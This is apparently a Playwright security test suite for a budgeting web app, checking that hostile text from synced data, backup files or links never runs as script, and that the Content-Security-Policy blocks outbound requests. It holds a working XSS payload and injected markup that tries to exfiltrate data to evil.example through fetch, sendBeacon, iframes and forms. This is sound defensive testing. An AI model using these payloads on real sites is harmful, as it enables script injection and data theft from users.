// Someone else's text must never run as code in Piggy. Every piece of text the app can be given (entries, categories,
// trips, bills, goals, settings from the sheet, a backup file, the link it's opened with) is filled with markup that
// would run a script if it were ever put on the page unescaped, then every tab and popup is opened.
'use strict';
var t = require('../support/fixtures'), test = t.test, expect = t.expect, b = t.boot;

var BAD = '"\'><img src=x onerror="window.__pwn=1" data-pwn>';

// put BAD in every text (and, with `all`, in place of every number and yes/no too)
function poison(v, all, key) {
  if (Array.isArray(v)) return v.map(function (x) { return poison(x, all, key); });
  if (v && typeof v === 'object') { var o = {}; Object.keys(v).forEach(function (k) { o[k] = poison(v[k], all, k); }); return o; }
  if (typeof v === 'string') return /^\d{4}-\d\d-\d\d$/.test(v) && !all ? v : v + BAD;
  return all && v !== null ? v + BAD : v;
}
// what an attacker would leave in the synced settings: every list the app keeps, with hostile names and values
function badPrefs() {
  var k = 2026 * 12 + 10, o = function (v) { var x = {}; x['groceries' + BAD] = v; x.groceries = v; x[BAD] = v; return x; };
  return { cfg: { pal: BAD, mode: BAD, style: BAD, corners: BAD, cards: BAD, density: BAD, fsize: BAD, bg: BAD, glass: BAD, icon: BAD, iconc: BAD, appname: BAD, launchAdd: false },
    order: { groups: [BAD, 'bills'], cats: o([BAD, 'groceries']) }, catGroup: o(BAD), alerts: { on: true, email: BAD, days: BAD }, yearly: o([BAD, k]), roll: o(BAD), hideV: o(BAD),
    pay: { n: BAD, every: BAD, a: BAD, c: BAD, d: BAD }, up: [{ id: BAD, n: BAD, c: BAD, a: BAD, d: '2026-11-25', name: BAD }], hu: k, bc: 0, bm: o(BAD), bl: o(BAD), dv: o({ v: BAD, at: Date.UTC(2026, 10, 18), n: BAD }),
    sp: { x1: { id: BAD, v: BAD, c: 'shopping' + BAD, a: 100, n: 4, s: k - 1, note: BAD } }, ck: o(BAD), co: o(BAD), ds: o(BAD), bmo: 0, td: o(BAD), ap: o(BAD), tc: o(BAD), at: Date.UTC(2026, 10, 1) };
}
async function crawl(page) {
  var seen = [];
  async function look(where) {
    var r = await page.evaluate(function () { return { ran: !!window.__pwn, made: Array.prototype.map.call(document.querySelectorAll('[data-pwn]'), function (e) { return (e.parentNode.outerHTML || '').slice(0, 300); }).slice(0, 2) }; });
    if (r.ran || r.made.length) { seen.push(where + ': ' + (r.made[0] || 'ran')); await page.evaluate(function () { window.__pwn = 0; document.querySelectorAll('[data-pwn]').forEach(function (e) { e.remove(); }); }); }
  }
  await page.waitForTimeout(400);
  await look('opening');
  var tabs = [['month'], ['activity'], ['trends'], ['plan', 'budget'], ['plan', 'bills'], ['plan', 'trips'], ['plan', 'goals'], ['plan', 'whatif'], ['plan', 'plan']];
  for (var i = 0; i < tabs.length; i++) {
    await page.evaluate(function (x) { var R = window.__runway; R.closeSheet(); R.UI.tab = x[0]; if (x[1]) R.UI.psec = x[1]; try { R.render(); } catch (e) {} document.querySelectorAll('details').forEach(function (d) { d.open = true; }); }, tabs[i]);
    await look(tabs[i].join('/'));
    // press what can be pressed on the tab, one at a time (redrawing in between), to reach what only opens by hand
    var n = await page.evaluate(function () { return document.querySelectorAll('#view [data-act]').length; }), step = Math.max(1, Math.floor(n / 45));
    for (var j = 0; j < n; j += step) {
      await page.evaluate(function (a) {
        var R = window.__runway; try { R.closeSheet(); R.UI.tab = a[0][0]; if (a[0][1]) R.UI.psec = a[0][1]; R.render(); } catch (e) {}
        var el = document.querySelectorAll('#view [data-act]')[a[1]]; if (el && !/^(export|copy|qlink|disconnect)/.test(el.getAttribute('data-act'))) el.click();
        document.querySelectorAll('details').forEach(function (d) { d.open = true; });
      }, [tabs[i], j]);
      await look(tabs[i].join('/') + ' press ' + j);
    }
  }
  var sheets = await page.evaluate(function () {
    var S = window.__runway.S, tr = (S.trips[0] || {}).name, c = (S.tx.filter(function (x) { return x.k === 'e'; })[0] || {}), g = (S.goals[0] || {}).name, r = (S.recur[0] || {}).name, sp = Object.keys(S.spreads || {})[0], up = ((S.up || [])[0] || {}).id;
    return [['edit', c.id], ['spplan', sp], ['settings'], ['settings', 'look'], ['news'], ['ajump'], ['cat', { c: c.c, k: 'e' }], ['tripassign', 2026 * 12 + 10], ['tripv', tr], ['tripedit', { name: tr }], ['tripfind', tr], ['plansave'], ['afilter'], ['insights'],
      ['bills'], ['recurmonth', 2026 * 12 + 10], ['recur'], ['recuredit', { name: r }], ['pcat', c.c], ['bchg', 2026 * 12 + 10], ['headsup'], ['upedit', up], ['bhist'], ['payset'], ['pnew'], ['owed'], ['checkin'], ['yreview', 2025], ['day', '2026-11-05'],
      ['status'], ['bulk'], ['goal', g], ['recap', 2026 * 12 + 9], ['starter'], ['welcome']];
  });
  for (i = 0; i < sheets.length; i++) {
    await page.evaluate(function (a) { var R = window.__runway; try { R.closeSheet(); R.openSheet(a[0], a[1]); } catch (e) {} document.querySelectorAll('details').forEach(function (d) { d.open = true; }); }, sheets[i]);
    await look('popup ' + sheets[i][0]);
  }
  return seen;
}

test('hostile text in the sheet never becomes part of the page', async function ({ page, mock, baseURL }) {
  test.setTimeout(180000);
  var real = mock.pullPayload.bind(mock);
  mock.pullPayload = function () { var d = real(); d.v = 24; d.prefs = null; d = poison(d); d.ok = true; d.tx.forEach(function (x) { x[0] = x[0][0]; }); d.recur.forEach(function (x) { x[8] = x[8][0]; }); d.prefs = badPrefs(); return d; };
  mock.v = 24;
  await b.boot(page, baseURL, { state: b.connectedState() });
  await b.synced(page);
  expect(await crawl(page)).toEqual([]);
});
// a backup file or saved copy where numbers are hostile text too, one kind of data at a time (all at once, a screen that
// fails to draw because of one would hide a hole in another)
var KINDS = {
  entries: function (st, d) {
    st.tx = d.tx.slice(-500).map(function (a, i) { return { id: 's' + i + BAD, k: a[0], y: a[1], m: a[2], r: BAD, v: a[4] + BAD, c: a[5], a: a[6], n: a[7] + BAD, d: a[8], tr: a[9], fs: i % 11 ? '' : 'x' + BAD, ow: i % 13 ? 0 : 5, pb: i % 17 ? '' : BAD }; });
    st.tx.slice(-60).forEach(function (x, i) { if (i % 6 === 1) x.a = BAD; if (i % 6 === 2) x.ow = BAD; if (i % 6 === 3) x.d = BAD; if (i % 6 === 4) x.c += BAD; if (i % 6 === 5) x.n = 'dinner $' + BAD + ' owed by ' + BAD; });
  },
  dates: function (st) { st.tx.slice(-40).forEach(function (x, i) { if (i % 4 === 0) x.m = BAD; if (i % 4 === 1) x.y = BAD; if (i % 4 === 2) x.k = BAD; }); },
  budget: function (st) { st.budget.forEach(function (x, i) { x.row = x.n = BAD; if (i % 4 === 1) x.a = BAD; if (i % 4 === 2) x.g += BAD; if (i % 4 === 3) x.c += BAD; if (i === 8) x.s = BAD; }); },
  trips: function (st) { st.trips.forEach(function (x, i) { x.name += BAD; x.notes = x.row = BAD; x.plan = { food: BAD }; if (i % 2) x.budget = BAD; if (i === 1) x.start = BAD; if (i === 2) x.end = BAD; }); st.tripCol = badPrefs().tc; },
  'bill names and amounts': function (st) { st.recur.forEach(function (x) { x.name += BAD; x.c += BAD; x.a = x.notes = BAD; }); },
  'bill days': function (st) { st.recur.forEach(function (x) { x.day = BAD; }); },
  'bill schedules': function (st) { st.recur.forEach(function (x, i) { if (i % 3 === 0) x.every = BAD; if (i % 3 === 1) x.unit = BAD; if (i % 3 === 2) x.start = BAD; }); },
  'goal amounts': function (st) { st.goals.forEach(function (x) { x.name += BAD; x.target = x.base = x.notes = x.c = BAD; }); },
  'goal dates': function (st) { st.goals.forEach(function (x, i) { x[i % 2 ? 'by' : 'start'] = BAD; }); },
  'spread purchases': function (st) {
    st.tx.slice(-3).forEach(function (x, i) { x.id = 'sp' + i; x.sp = 'x1'; });
    st.spreads = { x1: { id: 'x1', v: BAD, c: 'shopping', tot: 400, n: BAD, from: 2026 * 12 + 9, note: BAD }, x2: { v: BAD, c: BAD, a: BAD, tot: BAD, n: 4, from: 2026 * 12 + 9 }, x3: { v: BAD, c: 'shopping', tot: 300, n: 3, from: BAD, done: BAD } };
  },
  'saved choices': function (st) { var p = badPrefs(); Object.assign(st, { order: p.order, catGroup: p.catGroup, alerts: p.alerts, yearly: p.yearly, roll: p.roll, hideV: p.hideV, bmark: p.bm, blink: p.bl, devs: p.dv, checkin: p.ck, ciOk: p.co, dis: p.ds, tdis: p.td, autopay: p.ap }); },
  'pay and coming up': function (st) { var p = badPrefs(); st.pay = p.pay; st.up = p.up; },
  'app settings': function (st) { st.cfg = Object.assign(st.cfg, badPrefs().cfg, { url: BAD, pass: BAD }); },
  status: function (st) { Object.assign(st, { scriptV: BAD, syncErr: BAD, lastSync: BAD, lastPull: BAD, pullMs: BAD, pullInfo: { ms: BAD, t: BAD, cached: BAD, watch: BAD }, watch: BAD, lastVer: BAD, newsSeen: BAD, push: { id: BAD, token: BAD, bills: BAD },
    errlog: [{ at: BAD, m: BAD, n: BAD }], seed: { tabs: [BAD], from: [BAD], stale: true }, outbox: [{ op: BAD, oid: BAD }, { op: 'add', oid: 'o', tid: BAD, tx: { v: BAD, c: BAD, a: BAD } }] }); },
  plan: function (st) { st.plan = { src: 'budget', y: 2027, start: 2027 * 12, vals: { groceries: BAD }, wi: { mode: 'build', inc: BAD, save: BAD, sc: { items: [{ id: BAD, t: 'out', n: BAD, a: BAD, per: BAD }, { id: 2, t: 'cat', c: BAD, a: BAD, dir: BAD }, { id: 3, t: 'pct', n: BAD, a: 3 }, { id: 4, t: 'once', n: BAD, a: BAD }], rev: 500, ramp: BAD, tax: BAD, payN: BAD, want: BAD, seq: BAD } } }; }
};
Object.keys(KINDS).forEach(function (kind) {
  test('a hostile backup or saved copy never becomes part of the page: ' + kind, async function ({ page, mock, baseURL }) {
    test.setTimeout(180000);
    var d = mock.pullPayload(), st = b.connectedState();
    Object.assign(st, { noSheet: true, scriptV: 24 }); st.cfg = { url: '', pass: '' };
    st.tx = d.tx.slice(-900).map(function (a, i) { return { id: 's' + i, k: a[0], y: a[1], m: a[2], r: a[3], v: a[4], c: a[5], a: a[6], n: a[7], d: a[8], tr: a[9], fs: a[10], ow: a[11], pb: a[12] }; });
    st.budget = d.budget.map(function (x) { return { s: x[0], g: x[1], c: x[2], a: x[3], row: x[4], n: x[5] }; });
    st.trips = d.trips.map(function (x) { return { name: x[0], start: x[1], end: x[2], budget: x[3], notes: x[4], row: x[5], plan: {} }; });
    st.recur = d.recur.map(function (x) { return { name: x[0], c: x[1], a: x[2], day: x[3], notes: x[5], every: x[7], unit: x[8], start: x[9] }; });
    st.goals = d.goals.map(function (x) { return { name: x[0], target: x[1], by: x[2], c: x[3], base: x[4], start: x[5], notes: x[6] }; });
    KINDS[kind](st, d);
    await b.boot(page, baseURL, { state: st });
    expect(await crawl(page)).toEqual([]);
  });
});
test('a hostile link to Piggy never becomes part of the page', async function ({ page, mock, baseURL }) {
  var q = encodeURIComponent(BAD);
  await b.boot(page, baseURL, { state: b.connectedState(), query: '?name=' + encodeURIComponent('<img data-pwn>') + '&icon=' + q + '&color=' + q + '&add=' + q + '#' + q });
  expect(await crawl(page)).toEqual([]);
});

// ---- the browser's own guard (Content-Security-Policy in index.html, and public/_headers)
['webkit', 'chromium'].forEach(function (name) {
  test('if hostile markup ever did get on the page, the browser refuses to run it or send anything out (' + name + ')', async function ({ baseURL }) {
    var br = await require('@playwright/test')[name].launch(), ctx = await br.newContext(b.contextOptions()), page = await ctx.newPage(), out = [];
    var m = new (require('../support/mock-sheet').MockSheet)(); await m.attach(ctx);
    await ctx.route(/evil\.example/, function (r) { out.push(r.request().url()); return r.fulfill({ status: 200, headers: { 'Access-Control-Allow-Origin': '*' }, body: 'x' }); });
    await b.boot(page, baseURL, { state: b.connectedState() });
    await b.synced(page);
    var ran = await page.evaluate(async function () {
      window.__pwn = [];
      var d = document.createElement('div'); document.body.appendChild(d);
      d.innerHTML = '<img src=x onerror="window.__pwn.push(1)"><svg onload="window.__pwn.push(2)"></svg><details open ontoggle="window.__pwn.push(3)"></details>' +
        '<iframe srcdoc="<script>parent.__pwn.push(4)</scr' + 'ipt>"></iframe><iframe src="https://evil.example/frame"></iframe><img src="https://evil.example/i.png?leak">' +
        '<iframe src="javascript:parent.__pwn.push(5)"></iframe><object data="https://evil.example/o"></object><form action="https://evil.example/f"><button id="evilgo">x</button></form>';
      var s = document.createElement('script'); s.src = 'https://evil.example/s.js'; document.head.appendChild(s);
      document.getElementById('evilgo').click();
      var sent = await fetch('https://evil.example/?leak').then(function () { return true; }, function () { return false; });
      try { if (navigator.sendBeacon) navigator.sendBeacon('https://evil.example/b', 'leak'); } catch (e) {}
      await new Promise(function (r) { setTimeout(r, 700); });
      return { ran: window.__pwn, sent: sent };
    });
    await br.close();
    expect(ran).toEqual({ ran: [], sent: false });
    expect(out).toEqual([]);
  });
});
test('the site tells browsers not to frame it, guess file types or pass on its address', async function ({ request }) {
  var h = (await request.get('/')).headers();
  expect(h['content-security-policy']).toBe("frame-ancestors 'none'");
  expect([h['x-frame-options'], h['x-content-type-options'], h['referrer-policy']]).toEqual(['DENY', 'nosniff', 'no-referrer']);
  expect((await request.get('/fonts/dm-sans-latin.woff2')).headers()['cache-control']).toContain('immutable');
});

// ---- the connection
async function restore(page, info, backup) {
  var file = info.outputPath('b.json'); require('fs').writeFileSync(file, JSON.stringify(backup));
  await page.tap('header [data-act="settings"]');
  await page.locator('#sheet details[data-sec="backup"] > summary').tap();
  var imp = page.locator('#sheet [data-act="import"]'); await imp.tap();
  var ch = page.waitForEvent('filechooser'); await imp.tap(); await (await ch).setFiles(file);
  await expect(page.locator('#toast')).toContainText('Backup restored');
  return page.evaluate(function () { var c = window.__runway.S.cfg; return { url: c.url, pass: c.pass }; });
}
var EVIL = { v: 1, demo: false, outbox: [], tx: [{ id: 'b1', k: 'e', y: 2026, m: 10, d: '2026-11-02', v: 'X', c: 'groceries', a: 9, n: '' }] };
test('a backup file can’t move a connected phone to another sheet', async function ({ page, app }, info) {
  await app.boot({ state: b.connectedState() }); await app.synced();
  var st = b.connectedState();
  expect(await restore(page, info, Object.assign({}, EVIL, { cfg: { url: 'https://script.google.com/macros/s/SOMEONE-ELSE/exec', pass: 'theirs' } }))).toEqual({ url: st.cfg.url, pass: st.cfg.pass });
});
test('a backup file can’t connect a phone to an address that isn’t Google’s', async function ({ page, app }, info) {
  await app.boot({ state: Object.assign(b.connectedState(), { noSheet: true, cfg: { url: '', pass: '' }, tx: EVIL.tx }) });
  expect(await restore(page, info, Object.assign({}, EVIL, { cfg: { url: 'https://script.google.com.evil.example/x', pass: 'p' } }))).toEqual({ url: '', pass: '' });
});
test('connecting never puts the passcode in a web address', async function ({ page, app, mock }) {
  await app.boot({ state: Object.assign(b.connectedState(), { noSheet: true, cfg: { url: '', pass: '' }, tx: EVIL.tx }) });
  mock.v = 24;
  var urls = []; page.on('request', function (r) { urls.push(r.url()); });
  await page.tap('header [data-act="settings"]');
  if (!(await page.locator('#c_url').isVisible())) await page.locator('#sheet details[data-sec="conn"] > summary').tap();
  await page.fill('#c_url', b.connectedState().cfg.url); await page.fill('#c_pass', 'test-pass'); await page.tap('#c_go');
  await app.synced();
  expect(mock.log.filter(function (l) { return l.action === 'ping'; })[0].method).toBe('POST');
  expect(urls.filter(function (u) { return u.indexOf('test-pass') >= 0; })).toEqual([]);
});
test('new passcodes are long and random, and a guessable one is pointed out', async function ({ page, app }) {
  await app.boot({ state: Object.assign(b.connectedState(), { cfg: { url: b.connectedState().cfg.url, pass: 'maple-river-otter-42' } }) });
  await page.evaluate(function () { window.__runway.openSheet('settings', 'conn'); });
  await expect(page.locator('#weakpass')).toContainText('could be stronger');
  var a = await page.locator('#weakpass code').textContent();
  expect(a).toMatch(/^[a-z2-9]{4}(-[a-z2-9]{4}){3}$/);
  await page.evaluate(function (x) { var R = window.__runway; R.S.cfg.pass = x; R.closeSheet(); R.openSheet('settings', 'conn'); }, a);
  await expect(page.locator('#weakpass')).toHaveCount(0);
});
